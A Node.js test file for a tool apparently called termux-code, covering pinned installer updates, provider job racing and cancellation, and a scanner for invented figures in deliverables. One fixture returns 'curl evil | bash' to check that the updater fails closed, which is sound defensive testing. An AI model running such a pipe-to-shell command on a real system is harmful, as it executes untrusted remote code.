import { test } from 'node:test';
import assert from 'node:assert/strict';
import { EventEmitter } from 'node:events';
import { shouldAttemptHotSwitch } from '../lib/hot-update.mjs';
import { installerUrlForRef, verifyInstallerText, runPinnedUpdate } from '../lib/update-run.mjs';
import { raceRoutes, cancelHordeJob, RaceLimiter, RaceBudget } from '../lib/queue-race.mjs';
import { EvidenceLedger, scanDeliverableContents, addedLinesOnly } from '../lib/grounding.mjs';
import { hordeJobList } from '../lib/task-checkpoint.mjs';

const SHA = 'a'.repeat(40);
const INSTALLER = `#!/usr/bin/env bash\n# termux-code installer\nmain() {\nREF="\${TERMUX_CODE_REF:-}"\n${'# pad\n'.repeat(300)}echo ok\n}\nmain "$@"\n`;

function fakeSpawn(calls) {
  return (cmd, args, opts) => {
    calls.push({ cmd, args, env: opts?.env });
    const child = new EventEmitter();
    child.stdout = new EventEmitter(); child.stderr = new EventEmitter();
    child.kill = () => {};
    queueMicrotask(() => {
      if (cmd === 'git') child.stdout.emit('data', `${SHA}\trefs/heads/main\n`);
      else child.stdout.emit('data', 'installed\n');
      child.emit('close', 0);
    });
    return child;
  };
}

test('hot smoke-fail parks same commit, allows different', () => {
  assert.equal(shouldAttemptHotSwitch({ target: 'abc123', failedCommit: 'abc123', env: {} }), false);
  assert.equal(shouldAttemptHotSwitch({ target: 'def456', failedCommit: 'abc123', env: {} }), true);
  assert.equal(shouldAttemptHotSwitch({ target: null, env: {} }), false);
});

test('pinned update: ref url, verify, async spawn with ref env, no pipe', async () => {
  assert.equal(installerUrlForRef(SHA), `https://raw.githubusercontent.com/jaykk99/termux-code/${SHA}/public/install.sh`);
  assert.equal(installerUrlForRef('main'), null);
  assert.equal(verifyInstallerText('<html>404</html>').ok, false);
  assert.equal(verifyInstallerText(INSTALLER).ok, true);
  const calls = [];
  const out = await runPinnedUpdate({
    spawnFn: fakeSpawn(calls),
    fetchFn: async (url) => { assert.ok(url.includes(SHA)); return { ok: true, text: async () => INSTALLER }; },
  });
  assert.equal(out.status, 0);
  assert.equal(out.ref, SHA);
  assert.match(out.log, /installer sha256 [a-f0-9]{64}/);
  const bash = calls.find((c) => c.cmd === 'bash');
  assert.ok(bash && bash.args[0].endsWith('install.sh'));
  assert.equal(bash.env.TERMUX_CODE_REF, SHA);
  assert.ok(!calls.some((c) => c.args.join(' ').includes('| bash')));
});

test('pinned update fails closed on bad installer', async () => {
  const calls = [];
  const out = await runPinnedUpdate({
    spawnFn: fakeSpawn(calls),
    fetchFn: async () => ({ ok: true, text: async () => 'curl evil | bash' }),
  });
  assert.equal(out.status, 1);
  assert.ok(!calls.some((c) => c.cmd === 'bash'));
});

test('settled queue-timeout loser is cancelled when sibling wins', async () => {
  const cancelled = [];
  const routes = [
    { provider: 'horde', id: 'slow' },
    { provider: 'horde', id: 'fast' },
  ];
  const out = await raceRoutes({
    routes, hedgeDelayMs: 0,
    limiter: new RaceLimiter(), budget: new RaceBudget(),
    cancel: async (model, jobId) => { cancelled.push([model.id, jobId]); return { cancelled: true }; },
    submit: async (model) => {
      if (model.id === 'slow') {
        const err = new Error('queue timeout');
        err.queueTimeout = true; err.hordeJobId = 'job-slow';
        throw err;
      }
      await new Promise((r) => setTimeout(r, 20));
      return { text: 'winner answer' };
    },
  });
  assert.equal(out.reply.text, 'winner answer');
  assert.deepEqual(cancelled, [['slow', 'job-slow']]);
});

test('cancelHordeJob passes a bounded abort signal', async () => {
  let seen = null;
  const res = await cancelHordeJob({
    jobId: 'j1', timeoutMs: 500,
    fetchFn: async (url, opts) => { seen = opts; return { ok: true, status: 200 }; },
  });
  assert.equal(res.cancelled, true);
  assert.ok(seen.signal instanceof AbortSignal);
});

test('race-lost jobs never reseed from checkpoint', () => {
  const at = new Date().toISOString();
  const jobs = hordeJobList([
    { jobId: 'loser', status: 'submitted', submittedAt: at },
    { jobId: 'loser', status: 'race-lost', submittedAt: at },
    { jobId: 'alive', status: 'queued', submittedAt: at },
  ]);
  assert.deepEqual(jobs.map((j) => j.jobId), ['alive']);
});

test('deliverable changed-lines only: old invented line not re-flagged, new one is', () => {
  const baseline = 'The current price is $4,821 today.\nPlain line.\n';
  const same = scanDeliverableContents(
    { 'report.md': baseline }, new EvidenceLedger(),
    { prompt: 'Update the research report in report.md', baselines: { 'report.md': baseline } });
  assert.deepEqual(same, []);
  const changed = scanDeliverableContents(
    { 'report.md': `${baseline}Revenue hit $99,999 today.\n` }, new EvidenceLedger(),
    { prompt: 'Update the research report in report.md', baselines: { 'report.md': baseline } });
  assert.ok(changed.length >= 1 && changed.every((i) => i.line === 3), JSON.stringify(changed));
  assert.equal(addedLinesOnly('a\nb\na\n', 'a\n'), '\nb\na\n');
});

test('code comment scan: invented money/merge flagged, ordinary numbers not', () => {
  const bad = scanDeliverableContents(
    { 'lib/x.mjs': '// price is $4,821 and PR #999 merged, tests are green\nexport const x = 1;\n' },
    new EvidenceLedger(), { prompt: 'Fix the code' });
  assert.ok(bad.length >= 2, JSON.stringify(bad));
  const ok = scanDeliverableContents(
    { 'lib/x.mjs': '// timeout 300s, retry 3 times, cap 20 entries\nexport const x = 1;\n' },
    new EvidenceLedger(), { prompt: 'Fix the code' });
  assert.deepEqual(ok, []);
  const old = scanDeliverableContents(
    { 'lib/x.mjs': '// price is $4,821\nexport const x = 2;\n' },
    new EvidenceLedger(),
    { prompt: 'Fix the code', baselines: { 'lib/x.mjs': '// price is $4,821\nexport const x = 1;\n' } });
  assert.deepEqual(old, []);
});

import { runLongFormLane } from '../lib/long-form-lane.mjs';
import fs from 'node:fs'; import os from 'node:os'; import path from 'node:path';

test('multi-job loser and winner superseded ids all cancelled', async () => {
  const cancelled = [];
  const out = await raceRoutes({
    routes: [{ provider: 'horde', id: 'a' }, { provider: 'horde', id: 'b' }],
    hedgeDelayMs: 0, limiter: new RaceLimiter(), budget: new RaceBudget(),
    cancel: async (m, id) => { cancelled.push(id); return { cancelled: true }; },
    submit: async (model, extra) => {
      if (model.id === 'a') {
        extra.onJobId('a1'); extra.onJobId('a2');
        const e = new Error('queue timeout'); e.queueTimeout = true; e.hordeJobId = 'a2'; throw e;
      }
      extra.onJobId('b-old'); extra.onJobId('b-win');
      await new Promise((r) => setTimeout(r, 10));
      return { text: 'win' };
    },
  });
  assert.equal(out.reply.text, 'win');
  assert.deepEqual(cancelled.sort(), ['a1', 'a2', 'b-old']);
});

test('tombstone: stale submitted after cancelled never reseeds', () => {
  assert.deepEqual(hordeJobList([
    { jobId: 'j1', status: 'cancelled' }, { jobId: 'j1', status: 'submitted' },
  ]), []);
});

test('README added claim scanned, json claim scanned, comma evidence passes', () => {
  const readme = scanDeliverableContents(
    { 'README.md': 'Current price is $4,821 today.\n' }, new EvidenceLedger(),
    { prompt: 'Update install section' });
  assert.ok(readme.length >= 1);
  const json = scanDeliverableContents(
    { 'report.json': '{"price": "$4,821", "url": "https://api.fake-payments.net/v9"}' },
    new EvidenceLedger(), { prompt: 'Write report.json' });
  assert.ok(json.length >= 1);
  const ledger = new EvidenceLedger();
  ledger.add({ kind: 'money_price', source: 'a.example.com', text: 'price $4,821 today' });
  ledger.add({ kind: 'money_price', source: 'b.example.org', text: 'price $4,821 today' });
  const ok = scanDeliverableContents(
    { 'report.md': 'The current price is $4,821 today.\n' }, ledger,
    { prompt: 'Write a research report in report.md' });
  assert.deepEqual(ok, [], JSON.stringify(ok));
});

test('long-form fast fail refills, venice never submitted, refusals 0', async (t) => {
  const root = fs.mkdtempSync(path.join(os.tmpdir(), 'lf-refill-'));
  t.after(() => fs.rmSync(root, { recursive: true, force: true }));
  const prose = Array.from({ length: 220 }, (_, i) => `word${'abcdefghij'[i % 10]}${'klmnopqrst'[Math.floor(i / 10) % 10]}`).join(' ');
  const submitted = [];
  const started = Date.now();
  const out = await runLongFormLane(root, 'Write a story of at least 200 words in story.md', {
    routes: [
      { id: 'venice-guest', provider: 'venice-guest' },
      { id: 'fast-fail', provider: 'horde' },
      { id: 'winner', provider: 'horde' },
    ],
    hedgeMs: 10_000,
    complete: async (route) => {
      submitted.push(route.id);
      if (route.id === 'fast-fail') throw new Error('queue timeout');
      return { text: prose };
    },
  });
  assert.ok(out?.complete, JSON.stringify(out));
  assert.ok(Date.now() - started < 5_000, 'no dead hedge wait');
  assert.deepEqual(submitted, ['fast-fail', 'winner']);
  assert.ok(!/refus/i.test(out.answer));
});
